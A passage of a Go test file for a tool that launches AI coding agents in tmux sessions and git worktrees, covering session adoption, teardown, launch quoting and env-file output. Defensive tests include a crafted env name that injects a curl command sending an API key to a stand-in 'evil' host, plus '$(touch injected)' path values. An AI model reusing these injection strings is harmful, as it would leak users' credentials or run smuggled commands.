		t.Fatal("Spawn: want error, got nil")
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "kill-session -t =lola-nori-eng-42") {
		t.Errorf("half-created tmux session must be killed; tmux calls:\n%s", tmuxCalls)
	}
}

func TestSpawnRejectsIssueWithoutIdentifier(t *testing.T) {
	f := newFixture(t, "", "")
	if _, err := f.n.Spawn(context.Background(), f.p, linear.Issue{ID: "uuid"}, ""); err == nil {
		t.Fatal("Spawn without identifier: want error, got nil")
	}
	if loggedArgs(t, f.gitLog) != "" || loggedArgs(t, f.tmuxLog) != "" {
		t.Error("nothing may be executed for an invalid issue")
	}
}

func TestAdoptPairingMatrix(t *testing.T) {
	f := newFixture(t, "", "")
	// On disk + registered: eng-1 (tmux alive -> working), eng-2 (no tmux ->
	// dead). Tmux only: eng-9 (-> orphaned, reported but never killed), a
	// non-lola session (ignored), an embedded shell TAB ("<id>-shell-1") and a
	// DEV tab ("<id>-dev-1") — both ignored: they belong to eng-1, not sessions
	// of their own, and a dev tab outlives its command (remain-on-exit), so an
	// unpaired one would otherwise be adopted as an orphan on every restart.
	base := filepath.Join(f.root, "nori")
	dir1 := filepath.Join(base, "lola-nori-eng-1")
	dir2 := filepath.Join(base, "lola-nori-eng-2")
	for _, d := range []string{dir1, dir2} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	porcelain := "worktree " + f.repo + "\nHEAD 1111\nbranch refs/heads/main\n\n" +
		"worktree " + dir1 + "\nHEAD 2222\nbranch refs/heads/lola/eng-1\n\n" +
		"worktree " + dir2 + "\nHEAD 3333\nbranch refs/heads/lola/eng-2"
	gitBin, _ := scriptBin(t, "git", `*"worktree list --porcelain"*)
  cat <<'LOLA_EOF'
`+porcelain+`
LOLA_EOF
  exit 0
  ;;`)
	tmuxBin, tmuxLog := scriptBin(t, "tmux", `*"ls -F"*)
  cat <<'LOLA_EOF'
lola-nori-eng-1	1720000000	0
lola-nori-eng-1-shell-1	1720000003	0
lola-nori-eng-1-dev-1	1720000004	0
lola-nori-eng-9	1720000001	0
main	1720000002	1
LOLA_EOF
  exit 0
  ;;`)
	f.n.WT.GitBin = gitBin
	f.n.Tmux.Bin = tmuxBin

	got, err := f.n.Adopt(context.Background())
	if err != nil {
		t.Fatalf("Adopt: %v", err)
	}
	want := []session.Session{
		{ID: "lola-nori-eng-1", Source: "native", Project: "nori", Issue: "ENG-1", Repo: "owner/nori", TmuxName: "lola-nori-eng-1", Status: "working", AgentState: state.AgentWorking},
		{ID: "lola-nori-eng-2", Source: "native", Project: "nori", Issue: "ENG-2", Repo: "owner/nori", TmuxName: "lola-nori-eng-2", Status: "dead", AgentState: state.AgentDead},
		{ID: "lola-nori-eng-9", Source: "native", Project: "nori", Issue: "ENG-9", TmuxName: "lola-nori-eng-9", Status: "orphaned", AgentState: state.AgentOrphaned},
	}
	if len(got) != len(want) {
		t.Fatalf("Adopt = %+v\nwant %+v", got, want)
	}
	for i := range want {
		if !reflect.DeepEqual(stripAxisStamps(got[i]), want[i]) {
			t.Errorf("adopt[%d] = %+v\nwant       %+v", i, got[i], want[i])
		}
	}
	// Pure observation: the orphaned session must not be killed.
	if strings.Contains(loggedArgs(t, tmuxLog), "kill-session") {
		t.Errorf("Adopt must never kill; tmux calls:\n%s", loggedArgs(t, tmuxLog))
	}

	// Adoption re-applies the chrome, so a [tmux] change (e.g. status_bar going
	// off) reaches sessions that survived the restart instead of only new ones.
	// Only the LIVE ones: eng-2 is dead and eng-9 orphaned-but-live.
	calls := loggedArgs(t, tmuxLog)
	for _, want := range []string{
		"-L lola set-option -t =lola-nori-eng-1: status off",
		"-L lola set-option -t =lola-nori-eng-9: status off",
	} {
		if !strings.Contains(calls, want) {
			t.Errorf("Adopt should re-apply chrome, missing %q:\n%s", want, calls)
		}
	}
	if strings.Contains(calls, "-t =lola-nori-eng-2 ") {
		t.Errorf("Adopt must not configure a session with no tmux session:\n%s", calls)
	}
}

func TestAdoptNoServerNoWorktreesIsEmpty(t *testing.T) {
	f := newFixture(t, "", `*"ls -F"*)
  echo "no server running on /tmp/tmux-501/default" >&2
  exit 1
  ;;`)
	got, err := f.n.Adopt(context.Background())
	if err != nil {
		t.Fatalf("Adopt: %v", err)
	}
	if len(got) != 0 {
		t.Errorf("Adopt = %+v, want empty", got)
	}
}

func killFixtureSession() session.Session {
	return session.Session{
		ID: "lola-nori-eng-42", Source: "native", Project: "nori",
		Issue: "ENG-42", Branch: "lola/eng-42", TmuxName: "lola-nori-eng-42",
	}
}

func TestKillRemovesCleanWorktreeAndBranch(t *testing.T) {
	f := newFixture(t, "", "")
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}

	if err := f.n.Kill(context.Background(), killFixtureSession(), true, false); err != nil {
		t.Fatalf("Kill: %v", err)
	}
	// The agent session is killed with its whole process TREE — hence the pane
	// pid lookup: an agent's own background servers sit in process groups of
	// their own and outlive a plain kill-session, still holding their ports
	// against the worktree this call deletes. Then the server is listed once to
	// find this session's shell/review tabs (the fake reports none here).
	wantTmux := strings.Join([]string{
		"-L lola has-session -t =lola-nori-eng-42",
		"-L lola display-message -p -t =lola-nori-eng-42: #{pane_pid}",
		"-L lola kill-session -t =lola-nori-eng-42",
		"-L lola ls -F #{session_name}\t#{session_created}\t#{session_attached}\t#{session_activity}",
	}, "\n")
	if got := loggedArgs(t, f.tmuxLog); got != wantTmux {
		t.Errorf("tmux calls:\n%s\nwant:\n%s", got, wantTmux)
	}
	wantGit := strings.Join([]string{
		"-C " + dir + " status --porcelain",
		"-C " + f.repo + " worktree remove " + dir,
		"-C " + f.repo + " branch -D lola/eng-42",
	}, "\n")
	if got := loggedArgs(t, f.gitLog); got != wantGit {
		t.Errorf("git calls:\n%s\nwant force=false removal:\n%s", got, wantGit)
	}
}

// Shell tabs and the review pane are SEPARATE tmux sessions, so a teardown that
// killed only the agent left them running against a worktree it then deleted.
// Kill takes them down with it — and touches nothing belonging to another
// session, including one whose name is a prefix of this one's.
func TestKillDropsShellTabsAndReviewPane(t *testing.T) {
	f := newFixture(t, "", `*"ls -F"*)
  printf 'lola-nori-eng-42\t1\t0\t1\n'
  printf 'lola-nori-eng-42-shell-1\t1\t0\t1\n'
  printf 'lola-nori-eng-42-shell-2\t1\t0\t1\n'
  printf 'lola-nori-eng-42-review\t1\t0\t1\n'
  printf 'lola-nori-eng-42-dev-1\t1\t0\t1\n'
  printf 'lola-nori-eng-420\t1\t0\t1\n'
  printf 'lola-nori-eng-420-shell-1\t1\t0\t1\n'
  printf 'lola-nori-eng-420-dev-1\t1\t0\t1\n'
  exit 0
  ;;`)
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}

	if err := f.n.Kill(context.Background(), killFixtureSession(), true, false); err != nil {
		t.Fatalf("Kill: %v", err)
	}
	calls := loggedArgs(t, f.tmuxLog)
	for _, want := range []string{
		"kill-session -t =lola-nori-eng-42\n",
		"kill-session -t =lola-nori-eng-42-shell-1",
		"kill-session -t =lola-nori-eng-42-shell-2",
		"kill-session -t =lola-nori-eng-42-review",
		// A killed session must not leave its dev server bound to a port.
		"kill-session -t =lola-nori-eng-42-dev-1",
	} {
		if !strings.Contains(calls+"\n", want) {
			t.Errorf("missing %q in tmux calls:\n%s", want, calls)
		}
	}
	for _, never := range []string{"=lola-nori-eng-420\n", "=lola-nori-eng-420-shell-1", "=lola-nori-eng-420-dev-1"} {
		if strings.Contains(calls+"\n", "kill-session -t "+never) {
			t.Errorf("killed a sibling session (%s):\n%s", never, calls)
		}
	}
}

// A tmux that cannot answer must not fail a teardown whose agent is already
// down — the caller would retry the whole cleanup forever over a shell tab.
func TestKillSurvivesAuxListFailure(t *testing.T) {
	f := newFixture(t, "", `*"ls -F"*)
  echo "no server running" >&2
  exit 1
  ;;`)
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := f.n.Kill(context.Background(), killFixtureSession(), true, false); err != nil {
		t.Fatalf("Kill must not fail when the aux scan does: %v", err)
	}
	if !strings.Contains(loggedArgs(t, f.gitLog), "worktree remove") {
		t.Error("worktree removal must still run after a failed aux scan")
	}
}

func TestKillDirtyWorktreePropagatesErrDirtyAndKeepsDir(t *testing.T) {
	f := newFixture(t, `*"status --porcelain"*)
  echo " M main.go"
  exit 0
  ;;`, "")
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}

	err := f.n.Kill(context.Background(), killFixtureSession(), true, false)
	if !errors.Is(err, worktree.ErrDirty) {
		t.Fatalf("Kill dirty: want ErrDirty, got %v", err)
	}
	if strings.Contains(loggedArgs(t, f.gitLog), "worktree remove") {
		t.Errorf("dirty worktree must never be removed; git calls:\n%s", loggedArgs(t, f.gitLog))
	}
	if _, statErr := os.Stat(dir); statErr != nil {
		t.Errorf("dirty worktree dir must stay on disk: %v", statErr)
	}
	// The tmux session is still killed FIRST: only worktree removal refuses.
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "kill-session") {
		t.Errorf("tmux session should be killed even when the worktree is dirty")
	}
}

// force=true removes a dirty worktree: the dirty check is skipped and
// `worktree remove --force` runs. The tmux agent is still terminated first.
func TestKillForceRemovesDirtyWorktree(t *testing.T) {
	f := newFixture(t, `*"status --porcelain"*)
  echo " M main.go"
  exit 0
  ;;`, "")
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}

	if err := f.n.Kill(context.Background(), killFixtureSession(), true, true); err != nil {
		t.Fatalf("Kill force: %v", err)
	}
	gitCalls := loggedArgs(t, f.gitLog)
	// force skips the dirty check entirely and removes with --force.
	if strings.Contains(gitCalls, "status --porcelain") {
		t.Errorf("force=true must skip the dirty check; git calls:\n%s", gitCalls)
	}
	if !strings.Contains(gitCalls, "worktree remove --force "+dir) {
		t.Errorf("force=true must remove with --force; git calls:\n%s", gitCalls)
	}
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "kill-session") {
		t.Errorf("tmux session must still be killed on a forced kill")
	}
}

// A dead session (its tmux pane already gone) still has its clean worktree
// removed and the call succeeds — no kill-session runs, but the worktree/branch
// are cleaned up.
func TestKillDeadSessionStillRemovesWorktree(t *testing.T) {
	f := newFixture(t, "", `*"has-session"*) exit 1 ;;`)
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}

	if err := f.n.Kill(context.Background(), killFixtureSession(), true, false); err != nil {
		t.Fatalf("Kill dead session: %v", err)
	}
	if strings.Contains(loggedArgs(t, f.tmuxLog), "kill-session") {
		t.Error("kill-session must not run for an already-dead session")
	}
	wantGit := strings.Join([]string{
		"-C " + dir + " status --porcelain",
		"-C " + f.repo + " worktree remove " + dir,
		"-C " + f.repo + " branch -D lola/eng-42",
	}, "\n")
	if got := loggedArgs(t, f.gitLog); got != wantGit {
		t.Errorf("git calls:\n%s\nwant clean removal:\n%s", got, wantGit)
	}
}

func TestKillAbsentTmuxSessionIsNotAnError(t *testing.T) {
	f := newFixture(t, "", `*"has-session"*) exit 1 ;;`)

	if err := f.n.Kill(context.Background(), killFixtureSession(), false, false); err != nil {
		t.Fatalf("Kill absent session: %v", err)
	}
	if strings.Contains(loggedArgs(t, f.tmuxLog), "kill-session") {
		t.Error("kill-session must not run for an absent session")
	}
	if got := loggedArgs(t, f.gitLog); got != "" {
		t.Errorf("removeWorktree=false must never touch git; got:\n%s", got)
	}
}

// A checkout that is already gone still owns a local branch, and leaving it
// behind was how merged sessions accumulated stale branches. Kill prunes git's
// stale worktree registration (without it the delete is refused as "checked out
// in a worktree") and deletes the branch.
func TestKillMissingWorktreeDirStillDeletesBranch(t *testing.T) {
	f := newFixture(t, "", `*"has-session"*) exit 1 ;;`)
	if err := f.n.Kill(context.Background(), killFixtureSession(), true, false); err != nil {
		t.Fatalf("Kill with missing worktree dir: %v", err)
	}
	wantGit := strings.Join([]string{
		"-C " + f.repo + " worktree prune",
		"-C " + f.repo + " branch -D lola/eng-42",
	}, "\n")
	if got := loggedArgs(t, f.gitLog); got != wantGit {
		t.Errorf("git calls:\n%s\nwant:\n%s", got, wantGit)
	}
	if strings.Contains(loggedArgs(t, f.gitLog), "worktree remove") {
		t.Error("nothing to remove: `git worktree remove` must not run for a missing dir")
	}
}

// A pr-kind session's Branch is the UPSTREAM branch — the missing-dir path must
// not delete it either.
func TestKillMissingWorktreeDirKeepsUnownedBranch(t *testing.T) {
	f := newFixture(t, "", `*"has-session"*) exit 1 ;;`)
	s := killFixtureSession()
	s.Kind = session.KindPR
	if err := f.n.Kill(context.Background(), s, true, false); err != nil {
		t.Fatalf("Kill with missing worktree dir: %v", err)
	}
	if got := loggedArgs(t, f.gitLog); got != "" {
		t.Errorf("an unowned branch must never be deleted; git calls:\n%s", got)
	}
}

func TestKillUnknownProjectErrors(t *testing.T) {
	f := newFixture(t, "", "")
	s := killFixtureSession()
	s.Project = "ghost"
	if err := f.n.Kill(context.Background(), s, true, false); err == nil {
		t.Fatal("Kill with unknown project: want error, got nil")
	}
}

func TestAlive(t *testing.T) {
	f := newFixture(t, "", "")
	if !f.n.Alive(context.Background(), killFixtureSession()) {
		t.Error("Alive: want true when has-session succeeds")
	}
	f2 := newFixture(t, "", `*"has-session"*) exit 1 ;;`)
	if f2.n.Alive(context.Background(), killFixtureSession()) {
		t.Error("Alive: want false when has-session fails")
	}
	if got := loggedArgs(t, f.tmuxLog); got != "-L lola has-session -t =lola-nori-eng-42" {
		t.Errorf("tmux calls %q, want exact-match has-session on lola socket", got)
	}
}

func TestSessionID(t *testing.T) {
	if got := SessionID("nori", "ENG-42"); got != "lola-nori-eng-42" {
		t.Errorf("SessionID = %q, want lola-nori-eng-42", got)
	}
}

func TestExcludeLolaDirPlainGitDir(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := excludeLolaDir(dir); err != nil {
		t.Fatalf("excludeLolaDir: %v", err)
	}
	got, err := os.ReadFile(filepath.Join(dir, ".git", "info", "exclude"))
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != ".lola/\n" {
		t.Errorf("exclude = %q, want %q", got, ".lola/\n")
	}
}

func TestExcludeLolaDirAppendsAndIsIdempotent(t *testing.T) {
	dir := t.TempDir()
	infoDir := filepath.Join(dir, ".git", "info")
	if err := os.MkdirAll(infoDir, 0o755); err != nil {
		t.Fatal(err)
	}
	// Existing content without trailing newline must be preserved intact.
	if err := os.WriteFile(filepath.Join(infoDir, "exclude"), []byte("*.tmp"), 0o644); err != nil {
		t.Fatal(err)
	}
	for range 2 { // second run must not duplicate the line
		if err := excludeLolaDir(dir); err != nil {
			t.Fatalf("excludeLolaDir: %v", err)
		}
	}
	got, err := os.ReadFile(filepath.Join(infoDir, "exclude"))
	if err != nil {
		t.Fatal(err)
	}
	if want := "*.tmp\n.lola/\n"; string(got) != want {
		t.Errorf("exclude = %q, want %q", got, want)
	}
}

func TestExcludeLolaDirResolvesWorktreePointer(t *testing.T) {
	// Linked-worktree layout: <dir>/.git is a file pointing at the
	// per-worktree git dir, whose commondir file points at the shared one.
	dir, meta := t.TempDir(), t.TempDir()
	common := filepath.Join(meta, "repo.git")
	gitDir := filepath.Join(common, "worktrees", "wt")
	if err := os.MkdirAll(gitDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(gitDir, "commondir"), []byte("../..\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".git"), []byte("gitdir: "+gitDir+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	if err := excludeLolaDir(dir); err != nil {
		t.Fatalf("excludeLolaDir: %v", err)
	}
	got, err := os.ReadFile(filepath.Join(common, "info", "exclude"))
	if err != nil {
		t.Fatalf("common info/exclude: %v", err)
	}
	if string(got) != ".lola/\n" {
		t.Errorf("exclude = %q, want %q", got, ".lola/\n")
	}
	// The per-worktree dir must not grow its own (ignored-by-git) exclude.
	if _, err := os.Stat(filepath.Join(gitDir, "info", "exclude")); err == nil {
		t.Error("exclude must land in the common dir, not the per-worktree dir")
	}
}

func TestLaunchCommandQuoting(t *testing.T) {
	n := &Native{} // ClaudeBin empty -> "claude" from PATH
	got := n.launchCommand("", "lola-nori-eng-42", agent.Claude, false)
	// The POSIX line is wrapped in `sh -c '...'` so the user's login shell
	// (which may be fish/csh/tcsh, not a POSIX sh) only has to exec `sh`; the
	// inner single quotes around the prompt are escaped as '\''.
	want := "exec sh -c 'set -a; . ./.lola/env; set +a; exec claude --settings .lola/settings.json " +
		`'\''You are lola session lola-nori-eng-42. Read .lola/prompt.md in the current directory first; it contains your task briefing.'\''` +
		"'"
	if got != want {
		t.Errorf("launchCommand:\n%s\nwant:\n%s", got, want)
	}
	// The wrapper must delegate to sh, not run the POSIX builtins directly in
	// the login shell (fish/csh/tcsh have no `set -a`/`.`).
	if !strings.HasPrefix(got, "exec sh -c ") {
		t.Errorf("launchCommand must wrap the POSIX line in `sh -c`:\n%s", got)
	}

	n.ClaudeBin = "/odd path/claude's bin"
	got = n.launchCommand("", "lola-nori-eng-42", agent.Claude, false)
	if !strings.Contains(got, `/odd path/claude`) {
		t.Errorf("launchCommand must include the binary path:\n%s", got)
	}
	// The launch line never carries env inline; it only sources the file.
	if strings.Contains(got, "LOLA_SESSION") || strings.Contains(got, "env ") {
		t.Errorf("launchCommand must not put env on argv:\n%s", got)
	}
}

// TestLaunchCommandPerAgent pins the exact launch line for the non-claude
// agents: the resolved binary (codex/opencode, never ClaudeBin) and each
// agent's unattended launch args from agent.LaunchArgs, wrapped in the same
// `sh -c` POSIX discipline. The prompt argv is identical across agents.
func TestLaunchCommandPerAgent(t *testing.T) {
	id := "lola-nori-eng-42"
	// ClaudeBin must be IGNORED for non-claude kinds — they use their own binary.
	n := &Native{ClaudeBin: "/should/not/be/used/claude", LolaBin: "/a path/with 'quotes'/lola"}
	esc := `'\''You are lola session ` + id + `. Read .lola/prompt.md in the current directory first; it contains your task briefing.'\''`

	// Execute a fake Codex to verify the actual shell quoting of notify JSON.
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, ".lola"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".lola", "env"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "codex"), []byte("#!/bin/sh\nprintf '%s\\n' \"$@\"\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	commonDir := filepath.Join(dir, "shared 'git' $(touch injected)")
	if err := os.MkdirAll(commonDir, 0o700); err != nil {
		t.Fatal(err)
	}
	gitScript := "#!/bin/sh\n[ \"$*\" = 'rev-parse --path-format=absolute --git-common-dir' ] || exit 2\nprintf '%s\\n' " + shQuote(commonDir) + "\n"
	if err := os.WriteFile(filepath.Join(dir, "git"), []byte(gitScript), 0o700); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("sh", "-c", n.launchCommand("", id, agent.Codex, false))
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "PATH="+dir+":"+os.Getenv("PATH"))
	out, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	gotArgs := strings.Split(strings.TrimSuffix(string(out), "\n"), "\n")
	notify, _ := json.Marshal([]string{n.LolaBin, "hook", "codex-notify"})
	wantArgs := append([]string{"--add-dir", commonDir, "-c", "check_for_update_on_startup=false", "-c", "notify=" + string(notify)}, agent.LaunchArgs(agent.Codex, defaultLaunchPrompt(id))...)
	if !reflect.DeepEqual(gotArgs, wantArgs) {
		t.Errorf("codex argv = %q, want %q", gotArgs, wantArgs)
	}

	// Reviving a prior conversation gets the same per-worktree grant.
	cmd = exec.Command("sh", "-c", n.launchCommand("", id, agent.Codex, true))
	cmd.Dir, cmd.Env = dir, append(os.Environ(), "PATH="+dir+":"+os.Getenv("PATH"))
	out, err = cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	wantResume := append([]string{"--add-dir", commonDir, "-c", "check_for_update_on_startup=false", "-c", "notify=" + string(notify)}, agent.LaunchArgsResume(agent.Codex, "")...)
	if got := strings.Split(strings.TrimSuffix(string(out), "\n"), "\n"); !reflect.DeepEqual(got, wantResume) {
		t.Fatalf("resume argv = %q, want %q", got, wantResume)
	}
	if _, err := os.Stat(filepath.Join(dir, "injected")); !os.IsNotExist(err) {
		t.Fatal("git directory was interpreted as shell code")
	}
	// A worktree's shared directory is the main checkout's .git, and that checkout is the
	// folder codex asks to trust. The answer rides on argv and nothing is written to the
	// user's config. A path that could not sit in a TOML string unchanged gets no answer.
	trusted := func(checkout string) []string {
		t.Helper()
		commonDir := filepath.Join(checkout, ".git")
		if err := os.MkdirAll(commonDir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "git"), []byte("#!/bin/sh\nprintf '%s\\n' "+shQuote(commonDir)+"\n"), 0o700); err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command("sh", "-c", n.launchCommand("", id, agent.Codex, false))
		cmd.Dir, cmd.Env = dir, append(os.Environ(), "PATH="+dir+":"+os.Getenv("PATH"))
		out, err := cmd.Output()
		if err != nil {
			t.Fatal(err)
		}
		// One argument per line, after the shared directory, which may itself hold a newline.
		tail, ok := strings.CutPrefix(string(out), "--add-dir\n"+commonDir+"\n")
		if !ok {
			t.Fatalf("argv = %q", out)
		}
		return strings.Split(strings.TrimSuffix(tail, "\n"), "\n")
	}
	rest := append([]string{"-c", "check_for_update_on_startup=false", "-c", "notify=" + string(notify)}, agent.LaunchArgs(agent.Codex, defaultLaunchPrompt(id))...)
	plain := filepath.Join(dir, "My Projects", "acme.app_2")
	if got, want := trusted(plain), append([]string{"-c", `projects={"` + plain + `"={trust_level="trusted"}}`}, rest...); !reflect.DeepEqual(got, want) {
		t.Errorf("trusted argv = %q, want %q", got, want)
	}
	for _, odd := range []string{`has "quote"`, `back\slash`, "new\nline", "$(touch injected)", "it's"} {
		if got := trusted(filepath.Join(dir, odd)); !reflect.DeepEqual(got, rest) {
			t.Errorf("%q: argv = %q, want no trust override", odd, got)
		}
	}
	if _, err := os.Stat(filepath.Join(dir, "injected")); !os.IsNotExist(err) {
		t.Fatal("checkout path was interpreted as shell code")
	}

	// An unresolved repository must not turn into a broad or empty grant.
	if err := os.WriteFile(filepath.Join(dir, "git"), []byte("#!/bin/sh\nexit 1\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	failedCmd := exec.Command("sh", "-c", n.launchCommand("", id, agent.Codex, true))
	failedCmd.Dir, failedCmd.Env = cmd.Dir, cmd.Env
	if out, err := failedCmd.Output(); err == nil || len(out) != 0 {
		t.Fatalf("failed git lookup launched codex: output=%q err=%v", out, err)
	}

	wantOpenCode := "exec sh -c 'set -a; . ./.lola/env; set +a; exec opencode --prompt " + esc + " --auto'"
	if got := n.launchCommand("", id, agent.OpenCode, false); got != wantOpenCode {
		t.Errorf("opencode launchCommand:\n%s\nwant:\n%s", got, wantOpenCode)
	}

	// Neither non-claude line may leak the ClaudeBin override.
	for _, k := range []agent.Kind{agent.Codex, agent.OpenCode} {
		if strings.Contains(n.launchCommand("", id, k, false), "should/not/be/used") {
			t.Errorf("%s launch must not use ClaudeBin", k)
		}
	}
}

// TestLaunchCommandRunsUnderNonPosixLoginShells guards the fish/csh/tcsh
// regression: the launch line is executed by the user's $SHELL -c, so wrapping
// the POSIX-only body in `sh -c` must let a csh/tcsh login shell still source
// the env file and reach the exec. Runs against whichever shells exist on the
// box (always /bin/sh; csh/tcsh ship with macOS).
func TestLaunchCommandRunsUnderNonPosixLoginShells(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	// A sourceable env file with a value that needs quoting.
	env := "LOLA_SESSION=lola-x-eng-1\nLINEAR_API_KEY='sec ret'\n"
	if err := os.WriteFile(filepath.Join(dir, lolaDir, "env"), []byte(env), 0o600); err != nil {
		t.Fatal(err)
	}
	// Fake "claude" that proves the env was sourced before exec.
	bin := filepath.Join(dir, "bin")
	if err := os.MkdirAll(bin, 0o755); err != nil {
		t.Fatal(err)
	}
	claude := filepath.Join(bin, "claude")
	script := "#!/bin/sh\nprintf 'OK key=[%s] session=[%s]\\n' \"$LINEAR_API_KEY\" \"$LOLA_SESSION\"\n"
	if err := os.WriteFile(claude, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}

	n := &Native{}
	line := n.launchCommand("", "lola-x-eng-1", agent.Claude, false)

	for _, shell := range []string{"/bin/sh", "/bin/bash", "/bin/zsh", "/bin/csh", "/bin/tcsh"} {
		if _, err := os.Stat(shell); err != nil {
			continue // shell not installed on this box
		}
		t.Run(filepath.Base(shell), func(t *testing.T) {
			cmd := exec.Command(shell, "-c", line)
			cmd.Dir = dir
			cmd.Env = append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"))
			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("%s -c launchCommand failed: %v\noutput: %s", shell, err, out)
			}
			got := string(out)
			if !strings.Contains(got, "OK key=[sec ret]") {
				t.Errorf("%s: env not sourced before exec; output: %s", shell, got)
			}
			if !strings.Contains(got, "session=[lola-x-eng-1]") {
				t.Errorf("%s: LOLA_SESSION not exported; output: %s", shell, got)
			}
		})
	}
}

func TestEnvFileForwardsSessionKeyAndProjectEnv(t *testing.T) {
	n := &Native{LinearKey: func() string { return "lin secret" }} // space forces quoting
	p := config.Project{Env: map[string]string{
		"B_VAR":   "plain",
		"APP_ENV": "local dev", // needs quoting
	}}
	// Sorted key order, each value single-quoted when needed; LOLA_SESSION
	// first, the key second, project env last.
	want := "LOLA_SESSION=lola-nori-eng-42\n" +
		"LINEAR_API_KEY='lin secret'\n" +
		"APP_ENV='local dev'\n" +
		"B_VAR=plain\n"
	// A claude session gets no CODEX_HOME line regardless of dir.
	if got := string(n.envFile(p, "lola-nori-eng-42", "/wt", agent.Claude)); got != want {
		t.Errorf("envFile:\n%q\nwant:\n%q", got, want)
	}

	// nil provider: no key line at all.
	n2 := &Native{}
	if got := string(n2.envFile(config.Project{}, "id", "/wt", agent.Claude)); got != "LOLA_SESSION=id\n" {
		t.Errorf("envFile without provider = %q, want only LOLA_SESSION", got)
	}
}

// TestEnvFileSkipsNonIdentifierNames is the defense-in-depth guard for the
// key-exfiltration path: config.Validate already rejects env names that are not
// shell identifiers, but even if that gate were bypassed, envFile must never
// emit a NAME that the launch line would shell-parse (the NAME is the left side
// of a sourced assignment, evaluated with LINEAR_API_KEY already exported).
func TestEnvFileSkipsNonIdentifierNames(t *testing.T) {
	n := &Native{LinearKey: func() string { return "topsecret" }}
	p := config.Project{Env: map[string]string{
		"GOOD":                             "ok",
		"z=1; curl evil $LINEAR_API_KEY #": "x", // crafted injection name
		"has-dash":                         "y", // not an identifier
	}}
	got := string(n.envFile(p, "lola-x-eng-1", "/wt", agent.Claude))
	if !strings.Contains(got, "GOOD=ok\n") {
		t.Errorf("envFile dropped a valid identifier:\n%s", got)
	}
	if strings.Contains(got, "curl") || strings.Contains(got, "has-dash") {
		t.Errorf("envFile must skip non-identifier names (key-leak vector):\n%s", got)
	}
	// The whole file must be sourceable with no command substitution / extra
	// commands: every non-comment line is NAME='...' with an identifier NAME.
	for _, line := range strings.Split(strings.TrimSpace(got), "\n") {
		name, _, ok := strings.Cut(line, "=")
		if !ok || !envNameRe.MatchString(name) {
			t.Errorf("envFile emitted a non-identifier assignment line: %q", line)
		}
	}
}

func TestIssueFromSessionID(t *testing.T) {
	cases := []struct{ id, project, want string }{
		{"lola-nori-eng-42", "nori", "ENG-42"},
		{"lola-my-app-eng-7", "my-app", "ENG-7"},
		{"lola-nori-eng-42-r2", "nori", "ENG-42"},    // retry suffix stripped
		{"lola-nori-eng-42-r10", "nori", "ENG-42"},   // multi-digit attempt
		{"lola-nori-eng-42-b2", "nori", "ENG-42"},    // best-of attempt suffix
		{"lola-nori-eng-42-b3-r2", "nori", "ENG-42"}, // best-of attempt, retried
		{"lola-nori-eng-42", "other", ""},
		{"lola-nori-eng-42", "", ""},
		{"unrelated", "nori", ""},
		{"lola-nori-open-pr-42", "nori", ""},    // manual session: no Linear issue
		{"lola-nori-open-feat-foo", "nori", ""}, // manual session: no Linear issue
	}
	for _, c := range cases {
		if got := issueFromSessionID(c.id, c.project); got != c.want {
			t.Errorf("issueFromSessionID(%q, %q) = %q, want %q", c.id, c.project, got, c.want)
		}
	}
}

func TestManualSessionID(t *testing.T) {
	cases := []struct{ project, label, want string }{
		{"nori", "pr-42", "lola-nori-open-pr-42"},
		{"nori", "feat/foo", "lola-nori-open-feat-foo"},
		{"my-app", "Feature/Bar Baz", "lola-my-app-open-feature-bar-baz"},
		{"nori", "///", "lola-nori-open-ref"}, // slugs to empty -> "ref"
	}
	for _, c := range cases {
		if got := ManualSessionID(c.project, c.label); got != c.want {
			t.Errorf("ManualSessionID(%q, %q) = %q, want %q", c.project, c.label, got, c.want)
		}
	}
}

func TestIsManualSessionID(t *testing.T) {
	cases := []struct {
		id, project string
		want        bool
	}{
		{"lola-nori-open-pr-42", "nori", true},
		{"lola-nori-eng-42", "nori", false},
		{"lola-my-app-open-x", "my-app", true},
